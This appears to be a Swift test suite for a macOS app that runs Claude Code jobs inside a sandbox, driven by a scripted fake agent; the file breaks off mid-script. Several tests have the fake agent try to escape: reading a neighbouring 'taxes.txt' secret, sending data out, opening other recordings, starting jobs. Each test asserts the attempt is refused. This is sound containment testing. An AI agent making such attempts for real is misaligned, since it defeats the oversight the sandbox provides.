import Assist
@testable import Recorder
@testable import Agents
import Document
import Foundation
@testable import Jobs
import XCTest

/// The whole way, with a made-up Claude Code that says what the real one does: real processes, in the real sandbox.
final class JobEngineTests: XCTestCase {
    private let fm = FileManager.default
    private var root: URL!, project: URL!, movie: URL!, fake: URL!, engine: JobEngine!
    private let on = Box(true), most = Box(2), learned = Box<[String]>([])
    private var store: JobStore { JobStore(root: root) }

    override func setUpWithError() throws {
        continueAfterFailure = false
        let base = fm.temporaryDirectory.appendingPathComponent("ftc jobs' " + UUID().uuidString).resolvingSymlinksInPath()
        root = base.appendingPathComponent("recordings")
        project = root.appendingPathComponent("Course.ftc")
        try Package.create(project)
        movie = project.appendingPathComponent("media/REC_1.mov")
        try Data("the recording".utf8).write(to: movie)
        fake = base.appendingPathComponent("claude")
        try Data(Self.script.utf8).write(to: fake)
        try fm.setAttributes([.posixPermissions: 0o755], ofItemAtPath: fake.path)
        engine = make()
    }

    override func tearDownWithError() throws {
        engine.quit()
        for f in store.all() { XCTAssertEqual(JobSandbox.processes(f.id), [], "nothing is left running") }
        XCTAssertEqual(try Data(contentsOf: movie), Data("the recording".utf8))
        try? fm.removeItem(at: root.deletingLastPathComponent())
    }

    private func make(renew: @escaping @Sendable () -> Bool = { false }) -> JobEngine {
        let root = root!, fake = fake!, notes = root.deletingLastPathComponent().appendingPathComponent("notes"), on = on, most = most, learned = learned
        var setup = JobEngine.Setup(isOn: { on.value }, claude: { FileManager.default.isExecutableFile(atPath: fake.path) ? fake : nil }, tools: { desk, takes in
            let server = AgentServer(library: { AgentLibrary(root: root) }, folder: notes, mayCut: { true }, patience: 0.2, desk: { desk }, onlyTakes: takes)
            return { await server.answer($0) }
        })
        setup.atOnce = { most.value }
        setup.readable = { [root.deletingLastPathComponent().appendingPathComponent("bin")] }
        setup.learn = { s, t in learned.change { $0.append("\(s): \(t)") } }
        setup.lessons = { _ in ["Keep the hook short"] }
        setup.patience = 2
        setup.renew = renew
        setup.web = JobWeb(get: { url in
            let f = FileManager.default.temporaryDirectory.appendingPathComponent("engine-web-" + UUID().uuidString)
            try Data("from \(url.absoluteString)".utf8).write(to: f)
            return .init(file: f, type: "text/plain", size: try Data(contentsOf: f).count, address: url)
        }, video: { _ in throw JobTrouble("x") })
        return JobEngine(store: store, setup: setup)
    }

    private func ask(_ text: String, group: String? = nil) throws -> String {
        try engine.start(.init(sentence: text, project: project, skill: .init(name: "short"), inputs: [.init(kind: .take, id: "Course/REC_1", path: movie.path, title: "One")], group: group)).id
    }

    private func job(_ id: String) -> Job { store.find(id)!.job }

    @discardableResult private func wait(_ id: String, _ state: Job.State, _ seconds: Double = 25, file: StaticString = #filePath, line: UInt = #line) -> Job {
        let until = Date() + seconds
        while Date() < until, job(id).state != state || (state != .working && engine.working.contains(id)) { usleep(30_000) }
        XCTAssertEqual(job(id).state, state, "\(job(id).doing ?? "") \(steps(id).map(\.title))", file: file, line: line)
        return job(id)
    }

    private func steps(_ id: String) -> [JobStep] { JobLog.merged(JobLog.read(store.find(id)!.log).steps) }
    private func until(_ what: String, _ seconds: Double = 15, _ yes: () -> Bool) {
        let end = Date() + seconds
        while Date() < end, !yes() { usleep(30_000) }
        XCTAssertTrue(yes(), what)
    }

    /// It's past the try of the walls, which has the same mark, and its own child runs.
    private func sleeps(_ id: String) -> Bool {
        fm.fileExists(atPath: store.find(id)!.folder.appendingPathComponent("assets/icon.txt").path) && JobSandbox.processes(id).count >= 2
    }

    func testChatGPTOverlayCLIWithClaudePresentAndNoRetryConsent() throws {
        let suite = UUID().uuidString, defaults = UserDefaults(suiteName: suite)!
        defer { defaults.removePersistentDomain(forName: suite) }
        AIRoute.followPlan(.chatgpt, defaults)
        AIRoute.setPlanModel("chosen", .chatgpt, defaults)
        let route = OverlayRoute(defaults)
        let codex = fake.deletingLastPathComponent().appendingPathComponent("codex")
        let script = """
        #!/bin/sh
        echo "$@" >> "$0.args"
        cat >/dev/null
        if test -f "$0.limit"; then echo "weekly limit" >&2; exit 1; fi
        echo '{"action":"finish","summary":"Needs review","missing":"Caption was skipped.","from":0,"layers":""}'
        """
        try Data(script.utf8).write(to: codex)
        try fm.setAttributes([.posixPermissions: 0o755], ofItemAtPath: codex.path)
        try Data("#!/bin/sh\ntouch \"$0.invoked\"\nexit 1\n".utf8).write(to: fake)
        try fm.setAttributes([.posixPermissions: 0o755], ofItemAtPath: fake.path)
        var setup = engine.setup
        XCTAssertNotNil(setup.claude())
        setup.codex = CodexOverlays.client { codex }
        setup.resumeProblem = { route.retryProblem($0) }
        engine = JobEngine(store: store, setup: setup)
        var timeline = Timeline()
        timeline.notes = [Note("Add a caption", start: 1, end: 2, x: 0, y: 0)]
        let brief = OverlayBrief(timeline, take: movie, length: 3)
        let payload = route.request(brief, engine: try XCTUnwrap(route.plan), allowRetry: false)
        let request = JobRequest(sentence: brief.sentence, project: project,
                                 inputs: [.init(kind: .take, id: "Course/REC_1", path: movie.path)], overlays: payload)
        let id = try engine.start(request).id
        XCTAssertEqual(wait(id, .toReview, 8).overlays?.codexModel, "chosen")
        let args = try String(contentsOf: codex.appendingPathExtension("args"), encoding: .utf8)
        XCTAssertTrue(args.hasPrefix("exec --ephemeral "))
        XCTAssertTrue(args.contains("-m chosen "))
        try Data().write(to: codex.appendingPathExtension("limit"))
        let limited = try engine.start(request).id
        XCTAssertEqual(wait(limited, .failed, 8).overlays?.codexModel, "chosen")
        AIRoute.followPlan(.plan, defaults)
        let changed = OverlayRoute(defaults)
        setup.resumeProblem = { changed.retryProblem($0) }
        engine.quit()
        engine = JobEngine(store: store, setup: setup)
        XCTAssertThrowsError(try engine.carryOn(limited))
        XCTAssertFalse(fm.fileExists(atPath: fake.path + ".invoked"))
    }

    func testOverlayOnlyRouteWithoutClaudeKeepsSkillJobsBlocked() throws {
        var setup = engine.setup
        setup.claude = { nil }
        setup.codex = { model, _, _ in
            XCTAssertEqual(model, "chosen")
            return Data(#"{"action":"finish","summary":"Needs a logo.","missing":"Choose Claude to add the logo.","from":0,"layers":""}"#.utf8)
        }
        engine = JobEngine(store: store, setup: setup)
        XCTAssertThrowsError(try ask("Run a skill"))
        var overlays = Job.Overlays(notes: [.init(id: "first", text: "Logo")], whole: false)
        overlays.codexModel = "chosen"
        let request = JobRequest(sentence: Job.overlaysStart, project: project,
                                 inputs: [.init(kind: .take, id: "Course/REC_1", path: movie.path)], overlays: overlays)
        let id = try engine.start(request).id
        XCTAssertEqual(wait(id, .toReview, 8).overlays?.codexModel, "chosen")
        XCTAssertThrowsError(try ask("Run a skill"))
        on.change { $0 = false }
        XCTAssertThrowsError(try engine.start(request))
    }

    func testAJobFromStartToReview() throws {
        let id = try ask("FINISH")
        let done = wait(id, .toReview)
        XCTAssertEqual(done.results.map(\.path), ["exports/REC_1_short_v1 - My short"])
        XCTAssertEqual(Exports.of(movie).first?.videos.map(\.lastPathComponent), ["a.mp4"])
        XCTAssertEqual(done.money.claude, 0.41, accuracy: 0.001)
        XCTAssertEqual(done.money.paid, 0.02, accuracy: 0.001)
        XCTAssertNotNil(done.session)
        XCTAssertNil(done.owner)
        XCTAssertGreaterThan(done.worked, 0)
        let all = steps(id), titles = all.map(\.title)
        XCTAssertEqual(titles, ["FINISH", "Now the cuts.", "Listed the folder", "Made a picture of a road", "Made version 1"])
        XCTAssertEqual(all[2].seconds.map { $0 >= 0 }, true)
        XCTAssertNil(all[2].open)
        XCTAssertEqual(all[3].source, .reported)
        XCTAssertEqual(all[3].dollars, 0.02)
        let folder = store.find(id)!.folder
        let summary = try String(contentsOf: folder.appendingPathComponent("summary.md"), encoding: .utf8)
        XCTAssertTrue(summary.contains("Cut 2 repeats") && summary.contains("## Could not do"))
        // What it said is there whole, without the password in it.
        let raw = try String(contentsOf: folder.appendingPathComponent("raw.jsonl"), encoding: .utf8)
        XCTAssertTrue(raw.contains("tool_result"))
        for text in [raw, try String(contentsOf: folder.appendingPathComponent("log.jsonl"), encoding: .utf8)] { XCTAssertFalse(text.contains("hunter22hunter")) }
        // It was told the request, the lesson, and how it's started has no way around the limits.
        let told = try String(contentsOf: folder.appendingPathComponent("work/told.txt"), encoding: .utf8)
        XCTAssertTrue(told.contains("FINISH") && told.contains("Keep the hook short") && told.contains("Course/REC_1"))
        let words = try String(contentsOf: folder.appendingPathComponent("work/args.txt"), encoding: .utf8)
        for w in ["--strict-mcp-config", "--setting-sources", "dontAsk", "--disable-slash-commands"] { XCTAssertTrue(words.contains(w)) }
        XCTAssertFalse(words.contains("dangerously"))
        let given = try String(contentsOf: folder.appendingPathComponent("work/env.txt"), encoding: .utf8)
        XCTAssertFalse(given.contains("ANTHROPIC") || given.contains("XPC") || given.contains("SSH_AUTH"), given)
        try engine.approve(id)
        XCTAssertEqual(job(id).state, .done)
    }

    /// The pass Claude Code signs in with runs out after some hours, and inside the walls it can't get another. The app has it do that outside, and the job goes on by itself.
    func testASignInThatRanOutIsRenewed() throws {
        let id = try ask("EXPIRED")
        XCTAssertTrue(wait(id, .failed).doing?.contains("isn't signed in") == true, "nobody could renew it")
        engine.quit()
        let times = Counter()
        engine = make(renew: { times.add(); return true })
        let two = try ask("EXPIRED")
        XCTAssertEqual(wait(two, .toReview).results.count, 1)
        XCTAssertEqual(times.value, 1)
        XCTAssertTrue(steps(two).contains { $0.title.contains("renewed it") })
        XCTAssertTrue(try String(contentsOf: store.find(two)!.folder.appendingPathComponent("work/told.txt"), encoding: .utf8).contains("EXPIRED"), "from the start, because it hadn't begun")
        // A wrong key isn't one that ran out.
        wait(try ask("LOGIN"), .failed)
        XCTAssertEqual(times.value, 1)
    }

    private final class Counter: @unchecked Sendable {
        private let lock = NSLock()
        private var n = 0
        var value: Int { lock.withLock { n } }
        func add() { lock.withLock { n += 1 } }
    }

    func testAChangeIsAnotherVersion() throws {
        let id = try ask("FINISH")
        wait(id, .toReview)
        try engine.change(id, "Less zoom, FINISH")
        until("again") { job(id).results.count == 2 }
        let two = wait(id, .toReview)
        XCTAssertEqual(two.results.map(\.path), ["exports/REC_1_short_v1 - My short", "exports/REC_1_short_v2 - My short"])
        XCTAssertEqual(two.results[1].note, "Less zoom, FINISH")
        XCTAssertEqual(learned.value, ["short: Less zoom, FINISH"])
        XCTAssertEqual(two.money.claude, 0.82, accuracy: 0.001)
        XCTAssertTrue(try String(contentsOf: store.find(id)!.folder.appendingPathComponent("work/args.txt"), encoding: .utf8).contains("--resume"))
    }

    /// The limits, from where Claude is: everything it tries that it mustn't.
    func testTheLimitsHoldWhereClaudeIs() throws {
        try fm.createDirectory(at: project.appendingPathComponent("exports/REC_1_short_v1"), withIntermediateDirectories: true)
        let old = project.appendingPathComponent("exports/REC_1_short_v1/old.mp4")
        try Data("old".utf8).write(to: old)
        let id = try ask("ESCAPE")
        wait(id, .toReview)
        let said = try String(contentsOf: store.find(id)!.folder.appendingPathComponent("work/escape.txt"), encoding: .utf8)
        XCTAssertEqual(Set(said.split(separator: "\n").map(String.init)), ["recording kept", "exports kept", "log kept", "other take refused", "recording tools refused", "start refused", "internet refused", "ran"], said)
        XCTAssertEqual(try String(contentsOf: old, encoding: .utf8), "old")
        XCTAssertEqual(store.all().count, 1)
    }

    /// A program of the job gets what it asks for, through the app, and can send nothing.
    func testItDownloadsAndNeverSends() throws {
        let id = try ask("FETCH")
        _ = wait(id, .toReview)
        let folder = store.find(id)!.folder
        XCTAssertEqual(try String(contentsOf: folder.appendingPathComponent("work/fetched.txt"), encoding: .utf8), "got from https://example.com/a.txt\n405 403\nend\n")
        XCTAssertEqual(try String(contentsOf: folder.appendingPathComponent(".app/web.txt"), encoding: .utf8), "https://example.com/a.txt\n")
        XCTAssertTrue(steps(id).contains { $0.title == "Downloaded from example.com" })
        XCTAssertTrue(steps(id).contains { $0.title.contains("to send something") && $0.wrong == true })
    }

    func testItAsksAndGoesOn() throws {
        most.change { $0 = 1 }
        let id = try ask("ASK"), other = try ask("FINISH")
        let q = wait(id, .needsYou)
        XCTAssertEqual(q.question?.text, "Which logo?")
        XCTAssertEqual(q.question?.options, ["Old", "New"])
        // It doesn't hold up the other one.
        wait(other, .toReview)
        try engine.answer(id, "New")
        wait(id, .toReview)
        XCTAssertTrue(try String(contentsOf: store.find(id)!.folder.appendingPathComponent("work/told.txt"), encoding: .utf8).contains("answer: New"))
        XCTAssertThrowsError(try engine.answer(id, "Old"), "only once")
    }

    func testMoreThanFiveDollarsIsAsked() throws {
        let id = try ask("SPEND")
        let q = wait(id, .needsYou)
        XCTAssertEqual(try XCTUnwrap(q.question?.limit), 7, accuracy: 0.001)
        XCTAssertEqual(q.money.limit, 5)
        // It tried again at once, and that isn't a yes.
        XCTAssertTrue(try String(contentsOf: store.find(id)!.folder.appendingPathComponent("work/spend.txt"), encoding: .utf8).hasPrefix("no"))
        try engine.allow(id, true)
        let done = wait(id, .toReview)
        XCTAssertEqual(done.money.limit, 7)
        XCTAssertTrue(try String(contentsOf: store.find(id)!.folder.appendingPathComponent("work/spend.txt"), encoding: .utf8).hasPrefix("yes"))
    }

    func testStopInEveryState() throws {
        most.change { $0 = 1 }
        let one = try ask("SLEEP"), two = try ask("SLEEP"), waiting = try ask("SLEEP")
        until("its child runs") { sleeps(one) }
        engine.stop(waiting)
        XCTAssertEqual(job(waiting).state, .stopped)
        let bystander = Process()
        bystander.executableURL = URL(fileURLWithPath: "/bin/sleep")
        bystander.arguments = ["60"]
        try bystander.run()
        defer { bystander.terminate() }
        engine.stop(one)
        let stopped = wait(one, .stopped)
        XCTAssertEqual(JobSandbox.processes(one), [])
        XCTAssertTrue(bystander.isRunning)
        XCTAssertTrue(stopped.doing!.hasPrefix("Stopped by you") && stopped.doing!.contains("kept"), stopped.doing!)
        XCTAssertTrue(fm.fileExists(atPath: store.find(one)!.folder.appendingPathComponent("assets/icon.txt").path))
        // The next one starts, and goes on by itself.
        until("next") { sleeps(two) }
        engine.stop(two)
        wait(two, .stopped)
        let asks = try ask("ASK")
        wait(asks, .needsYou)
        engine.stop(asks)
        XCTAssertEqual(job(asks).state, .stopped)
        try engine.carryOn(one)
        wait(one, .working)
        engine.stop(one)
        wait(one, .stopped)
    }

    func testQuittingAndComingBack() throws {
        most.change { $0 = 1 }
        let one = try ask("SLEEP"), two = try ask("FINISH")
        until("runs") { sleeps(one) }
        engine.quit()
        XCTAssertEqual(JobSandbox.processes(one), [])
        XCTAssertEqual(job(one).state, .stopped)
        XCTAssertTrue(job(one).doing!.hasPrefix("OpenCam was closed"))
        XCTAssertEqual(job(two).state, .waiting, "what waited still does")
        engine = make()
        engine.recover()
        wait(two, .toReview)
        XCTAssertEqual(job(one).state, .stopped, "only the person continues it")
    }

    /// The app is gone without a word, and Claude still runs.
    func testAfterACrash() throws {
        let one = try ask("SLEEP")
        until("runs") { sleeps(one) }
        // As another start of the app sees it: working, by a program that isn't there.
        try JobStore.change(store.find(one)!.folder) { $0.owner = .init(pid: 99_999_9, since: 1) }
        let after = make()
        after.recover()
        XCTAssertEqual(JobSandbox.processes(one), [])
        XCTAssertEqual(job(one).state, .stopped)
        until("settled") { engine.working.isEmpty }
    }

    func testNothingStartsWhenItMustnt() throws {
        on.change { $0 = false }
        XCTAssertEqual(engine.block, .off)
        XCTAssertThrowsError(try ask("FINISH"))
        XCTAssertEqual(store.all(), [])
        on.change { $0 = true }
        let was = try Data(contentsOf: fake)
        try fm.removeItem(at: fake)
        XCTAssertEqual(engine.block, .noClaude)
        XCTAssertThrowsError(try ask("FINISH"))
        try was.write(to: fake)
        try fm.setAttributes([.posixPermissions: 0o755], ofItemAtPath: fake.path)
        // The whole home folder would open all of it. The walls can't be made, so nothing runs.
        let gone = try engine.start(.init(sentence: "FINISH", project: project, inputs: [.init(kind: .take, path: root.path + "/none.mov")])).id
        XCTAssertTrue(wait(gone, .failed).doing!.contains("isn't there anymore"))
        let id = try engine.start(.init(sentence: "FINISH", project: project, inputs: [.init(kind: .file, path: fm.homeDirectoryForCurrentUser.path)])).id
        let failed = wait(id, .failed)
        XCTAssertTrue(failed.doing!.contains("nothing was started"), failed.doing!)
        XCTAssertFalse(fm.fileExists(atPath: store.find(id)!.folder.appendingPathComponent("work/told.txt").path))
    }

    func testWhatGoesWrongIsSaid() throws {
        let id = try ask("LOGIN")
        XCTAssertTrue(wait(id, .failed).doing!.contains("isn't signed in"))
        let broken = try ask("BROKEN")
        XCTAssertTrue(wait(broken, .failed).doing!.contains("out of cheese"))
        XCTAssertNotNil(job(broken).next)
    }

    /// A render gives way to a recording, and to the other job's.
    func testARenderWaits() throws {
        // A program by that name that only waits.
        let bin = root.deletingLastPathComponent().appendingPathComponent("bin"), tool = bin.appendingPathComponent("ffmpeg")
        try fm.createSymbolicLink(at: bin, withDestinationURL: RanPrograms.folder())
        try Data("#include <unistd.h>\nint main(void) { sleep(120); return 0; }".utf8).write(to: bin.appendingPathComponent("a.c"))
        let cc = Process()
        cc.executableURL = URL(fileURLWithPath: "/usr/bin/cc")
        cc.arguments = ["-o", tool.path, bin.appendingPathComponent("a.c").path]
        try cc.run()
        cc.waitUntilExit()
        let one = try ask("RENDER \(tool.path)")
        func renders(_ id: String) -> [pid_t] { JobSandbox.processes(id).filter { p in var n = [CChar](repeating: 0, count: 64); proc_name(p, &n, 64); return String(cString: n) == "ffmpeg" } }
        func held(_ id: String) -> Bool {
            guard let p = renders(id).first else { return false }
            var i = proc_bsdinfo()
            return proc_pidinfo(p, PROC_PIDTBSDINFO, 0, &i, Int32(MemoryLayout<proc_bsdinfo>.size)) > 0 && i.pbi_status == UInt32(SSTOP)
        }
        until("renders") { !renders(one).isEmpty }
        XCTAssertFalse(held(one))
        engine.recording(true)
        until("held", 2) { held(one) }
        until("says so", 2) { job(one).doing == "Its render waits until the recording is over" }
        engine.recording(false)
        until("goes on", 2) { !held(one) }
        let two = try ask("RENDER \(tool.path)")
        until("the second is held") { held(two) }
        XCTAssertFalse(held(one))
        engine.stop(one)
        until("its turn", 10) { !renders(two).isEmpty && !held(two) }
        engine.stop(two)
        wait(two, .stopped)
    }

    /// With the Claude Code on this Mac. Only when asked for: RECORDER_CLAUDE=real uses the person's own sign-in and plan,
    /// RECORDER_CLAUDE=<port> talks to a stand-in for Anthropic on this Mac, and costs nothing.
    func testWithTheRealClaudeCode() throws {
        guard let how = ProcessInfo.processInfo.environment["RECORDER_CLAUDE"] else { throw XCTSkip("Set RECORDER_CLAUDE") }
        let program = fm.homeDirectoryForCurrentUser.appendingPathComponent(".local/bin/claude"), root = root!, notes = root.deletingLastPathComponent().appendingPathComponent("notes")
        var setup = JobEngine.Setup(isOn: { true }, claude: { program }, tools: { desk, takes in
            let server = AgentServer(library: { AgentLibrary(root: root) }, folder: notes, mayCut: { true }, patience: 0.2, desk: { desk }, onlyTakes: takes)
            return { await server.answer($0) }
        })
        setup.model = { "haiku" }
        if let port = UInt16(how) { setup.instead = (port, ["ANTHROPIC_BASE_URL": "http://127.0.0.1:\(port)", "ANTHROPIC_API_KEY": "made-up"]) }
        engine = JobEngine(store: store, setup: setup)
        let id = try engine.start(.init(sentence: "Write the word hello in result/hello.txt, with the Write tool. Then call finish_job with the summary \"Wrote hello\" and the kind short. Do nothing else.", project: project, inputs: [.init(kind: .take, id: "Course/REC_1", path: movie.path)])).id
        let until = Date() + 180
        while Date() < until, !job(id).state.isOver { usleep(100_000) }
        let end = job(id), folder = store.find(id)!.folder
        print("CLAUDE", end.state.rawValue, end.doing ?? "", "$\(end.money.claude)", "\(Int(end.worked)) s", folder.path)
        for s in steps(id) { print("STEP", s.kind.rawValue, s.title, s.wrong == true ? "WRONG" : "", String((s.got ?? "").prefix(1500))) }
        print("ERRORS", (try? String(contentsOf: folder.appendingPathComponent(".app/errors.txt"), encoding: .utf8)) ?? "")
        if let keep = ProcessInfo.processInfo.environment["RECORDER_KEEP"] { try? fm.copyItem(at: folder, to: URL(fileURLWithPath: keep)) }
        XCTAssertEqual(end.state, .toReview)
        XCTAssertEqual(end.results.count, 1)
    }

    /// A new tool has to be put on one side by someone who thought about it. What a job may use is `AgentServer.inAJob`. What it may not is here.
    func testEveryToolIsAllowedOrRefused() async throws {
        let refused: Set<String> = ["start_job", "list_jobs", "start_recording", "pause_recording", "resume_recording", "stop_recording", "recording_status", "import_video", "attach_camera_file", "save_version", "switch_version", "add_idea", "update_idea", "list_meetings", "get_meeting_notes"]
        let all = Set((AgentServer.tools(.standard) + IdeaTools.list() + AgentServer.jobTools(inside: false) + AgentServer.jobTools(inside: true)).compactMap { $0["name"] as? String }), allowed = Set(AgentServer.inAJob.keys)
        XCTAssertGreaterThan(all.count, 20)
        XCTAssertEqual(all.subtracting(allowed).subtracting(refused), [], "Put these in AgentServer.inAJob, or in the list here of what a job can't use")
        XCTAssertEqual(allowed.intersection(refused), [])
        // What says it only reads, and what changes a take, are told apart the same way in both places.
        for t in AgentServer.tools(.standard) + IdeaTools.list() {
            guard let name = t["name"] as? String, let changes = AgentServer.inAJob[name], let reads = (t["annotations"] as? [String: Any])?["readOnlyHint"] as? Bool else { continue }
            XCTAssertEqual(changes, !reads, name)
        }
        // And a job is really held to it.
        let store = store, root = root!, found = try store.make(Job(sentence: "x"), in: project)
        let server = AgentServer(library: { AgentLibrary(root: root) }, folder: root.appendingPathComponent("notes"), mayCut: { true }, desk: { JobDesk(store: store, mine: found.folder, isOn: { true }) }, onlyTakes: ["Course/REC_1"],
                                 footage: { _ in [] }, clips: ClipMaker(name: "x", lengths: 3...15, shapes: ["1:1"], price: { _ in nil }, missing: { nil }, start: { _ in "" }, finish: { _ in .init(data: Data(), dollars: nil) }), posts: PostCamera { _ in throw JobTrouble("No") }, gifs: GifFinder(find: { _ in [] }, fetch: { _ in throw JobTrouble("x") }), sounds: SoundFinder(find: { _ in [] }, fetch: { _, _ in throw JobTrouble("x") }), web: JobWeb(video: { _ in throw JobTrouble("x") }), opened: { _ in throw JobTrouble("No") })
        XCTAssertEqual(Set(server.tools(.standard).compactMap { $0["name"] as? String }), all.intersection(allowed))
        for name in refused.union(["a_tool_from_tomorrow"]) { XCTAssertThrowsError(try server.jobs(name, ["take": "Course/REC_1"]), name) }
        for (name, changes) in AgentServer.inAJob where changes {
            XCTAssertThrowsError(try server.jobs(name, ["take": "Course/REC_2"]), name)
            XCTAssertThrowsError(try server.jobs(name, [:]), name)
            XCTAssertNil(try server.jobs(name, ["take": "Course/REC_1"]), "goes on to the tool itself")
        }
    }

    /// An older take, in a folder with other things in it.
    func testATakeOutsideAProjectDoesntOpenItsFolder() throws {
        let desk = root.deletingLastPathComponent().appendingPathComponent("Desktop"), old = desk.appendingPathComponent("REC_9.mov")
        try fm.createDirectory(at: desk, withIntermediateDirectories: true)
        try Data("old take".utf8).write(to: old)
        try Data("SECRET".utf8).write(to: desk.appendingPathComponent("taxes.txt"))
        let id = try engine.start(.init(sentence: "PEEK", project: project, inputs: [.init(kind: .take, id: "x", path: old.path)])).id
        wait(id, .toReview)
        XCTAssertEqual(try String(contentsOf: store.find(id)!.folder.appendingPathComponent("work/peek.txt"), encoding: .utf8), "take: old take, beside it: ")
    }

    // MARK: A session outside the app

    func testASessionOutsideTheApp() async throws {
        let root = root!, on = on, store = store
        let server = AgentServer(library: { AgentLibrary(root: root) }, folder: root.deletingLastPathComponent().appendingPathComponent("notes"), mayCut: { true }, desk: { JobDesk(store: store, isOn: { on.value }) })
        func use(_ name: String, _ given: [String: Any]) async throws -> (text: String, wrong: Bool) {
            let line = try JSONSerialization.data(withJSONObject: ["jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": ["name": name, "arguments": given]] as [String: Any])
            let said = await server.answer(String(decoding: line, as: UTF8.self))
            let r = try XCTUnwrap((JSONSerialization.jsonObject(with: Data(XCTUnwrap(said).utf8)) as? [String: Any])?["result"] as? [String: Any])
            return ((r["content"] as! [[String: Any]])[0]["text"] as! String, r["isError"] as? Bool ?? false)
        }
        on.change { $0 = false }
        let no = try await use("start_job", ["sentence": "A reel", "takes": ["Course/REC_1"]])
        XCTAssertTrue(no.wrong && no.text.contains("off"), no.text)
        XCTAssertEqual(store.all(), [])
        on.change { $0 = true }
        let yes = try await use("start_job", ["sentence": "A reel", "takes": ["Course/REC_1"], "skill": "reel"])
        XCTAssertFalse(yes.wrong, yes.text)
        let id = try XCTUnwrap(store.all().first?.id)
        XCTAssertTrue(job(id).outside)
        XCTAssertEqual(engine.working, [], "the app runs nothing for it")
        engine.next()
        XCTAssertEqual(engine.working, [])
        _ = try await use("log_step", ["job": id, "title": "Cut the start", "dollars": 4.5, "tool": "pictures"])
        XCTAssertEqual(job(id).money.paid, 4.5)
        let spend = try await use("may_spend", ["job": id, "tool": "pictures", "dollars": 1])
        XCTAssertTrue(spend.text.hasPrefix("Not without asking"), spend.text)
        XCTAssertEqual(job(id).state, .needsYou)
        let early = try await use("log_step", ["job": id, "title": "Went on"])
        XCTAssertTrue(early.wrong)
        try engine.allow(id, false)
        XCTAssertEqual(job(id).state, .working)
        let got = try await use("get_job", ["job": id])
        XCTAssertTrue(got.text.contains("don't spend more"), got.text)
        let made = project.appendingPathComponent("exports/REC_1_reel_v1")
        try fm.createDirectory(at: made, withIntermediateDirectories: true)
        let bad = try await use("finish_job", ["job": id, "summary": "Cut", "kind": "reel", "folder": "/etc"])
        XCTAssertTrue(bad.wrong)
        let end = try await use("finish_job", ["job": id, "summary": "Cut the start", "kind": "reel", "folder": made.path])
        XCTAssertFalse(end.wrong, end.text)
        XCTAssertEqual(job(id).results.first?.path, "exports/REC_1_reel_v1")
        XCTAssertEqual(job(id).state, .toReview)
        // The app's own jobs aren't its business.
        let mine = try ask("SLEEP")
        let touch = try await use("log_step", ["job": mine, "title": "Hello"])
        XCTAssertTrue(touch.wrong)
        // Stopped by the person: it's told. A session that ended: so does its job.
        _ = try await use("start_job", ["sentence": "Another", "takes": ["Course/REC_1"]])
        let next = try XCTUnwrap(store.all().first { $0.job.sentence == "Another" }?.id)
        engine.stop(next)
        let told = try await use("log_step", ["job": next, "title": "Went on"])
        XCTAssertTrue(told.wrong && told.text.contains("stopped"), told.text)
    }

    // MARK: The made-up Claude Code

    static let script = #"""
    #!/usr/bin/perl
    use strict; use JSON::PP; use Socket; use IO::Handle;
    $| = 1;
    my $told = do { local $/; <STDIN> };
    my %a; for my $i (0..$#ARGV) { $a{$ARGV[$i]} = $ARGV[$i+1] // '' }
    sub put { my ($f, $t) = @_; open(my $o, '>', $f) or return 0; print $o $t; close $o; 1 }
    put('work/told.txt', $told); put('work/args.txt', join("\n", @ARGV)); put('work/env.txt', join("\n", map { "$_=$ENV{$_}" } sort keys %ENV));
    my $session = $a{'--resume'} || 'S-1';
    sub out { print encode_json($_[0]), "\n" }
    sub use_ { my ($id, $n, $in) = @_; out({type=>'assistant', session_id=>$session, message=>{content=>[{type=>'tool_use', id=>$id, name=>$n, input=>$in}]}}) }
    sub back { my ($id, $t) = @_; out({type=>'user', session_id=>$session, message=>{content=>[{type=>'tool_result', tool_use_id=>$id, content=>$t}]}}) }
    sub end { out({type=>'result', subtype=>'success', is_error=>JSON::PP::false, duration_ms=>1000, total_cost_usd=>0.41, result=>'Done.', session_id=>$session}); exit 0 }
    if ($told =~ /BROKEN/) { print STDERR "out of cheese\n"; exit 1 }
    out({type=>'system', subtype=>'init', session_id=>$session});
    if ($told =~ /LOGIN/) { out({type=>'result', subtype=>'success', is_error=>JSON::PP::true, total_cost_usd=>0, result=>'Invalid API key · Please run /login'}); exit 1 }
    if ($told =~ /EXPIRED/ && !-e 'work/renewed') { put('work/renewed', 'x'); out({type=>'result', subtype=>'success', is_error=>JSON::PP::true, total_cost_usd=>0, result=>'Failed to authenticate. API Error: 401 OAuth access token has expired. Re-authenticate to continue.'}); exit 1 }
    # The app's tools, over the same line as the real one.
    my $c = decode_json(do { open(my $f, '<', $a{'--mcp-config'}) or die; local $/; <$f> });
    my ($nc, @nc) = ($c->{mcpServers}{'opencam'}{command}, @{$c->{mcpServers}{'opencam'}{args}});
    socketpair(my $me, my $it, AF_UNIX, SOCK_STREAM, PF_UNSPEC) or die;
    if (!fork) { close $me; open(STDIN, '<&', $it); open(STDOUT, '>&', $it); exec $nc, @nc; exit 1 }
    close $it; $me->autoflush(1);
    my $n = 0;
    sub tool { my ($name, $in) = @_; $n++; print $me encode_json({jsonrpc=>'2.0', id=>$n, method=>'tools/call', params=>{name=>$name, arguments=>$in}}), "\n"; my $l = <$me>; my $r = decode_json($l)->{result}; return ($r->{content}[0]{text}, $r->{isError}) }
    sub finish { mkdir 'result'; put('result/a.mp4', 'video'); tool('finish_job', {summary=>'Cut 2 repeats', could_not=>'No logo found', kind=>'short', title=>'My short'}); end() }
    if ($told =~ /RENDER/) { my ($tool) = $told =~ /request>\s*RENDER (.*)/; use_('r', 'Bash', {command=>'ffmpeg', description=>'Put the video together'}); system($tool, '120'); end() }
    if ($told =~ /SLEEP|You were stopped/) { put('assets/icon.txt', 'icon'); use_('s', 'Bash', {command=>'sleep 120', description=>'Waited'}); system('/bin/sleep', '120'); end() }
    if ($told =~ /request>\s*ASK/) { my ($t) = tool('ask_person', {question=>'Which logo?', choices=>['Old', 'New']}); end() }
    if ($told =~ /SPEND|may spend/) {
        tool('log_step', {title=>'Made a picture', tool=>'pictures', dollars=>3}) if $told =~ /SPEND/;
        my ($t, $w) = tool('may_spend', {tool=>'pictures', dollars=>4});
        if ($t !~ /^Yes/) { ($t, $w) = tool('may_spend', {tool=>'pictures', dollars=>4}); put('work/spend.txt', ($t =~ /^Yes/ ? 'yes ' : 'no ') . $t); end() }
        put('work/spend.txt', 'yes'); finish();
    }
    if ($told =~ /PEEK/) {
        my ($movie) = $told =~ /its recording is (.*)/; (my $beside = $movie) =~ s{[^/]+$}{taxes.txt};
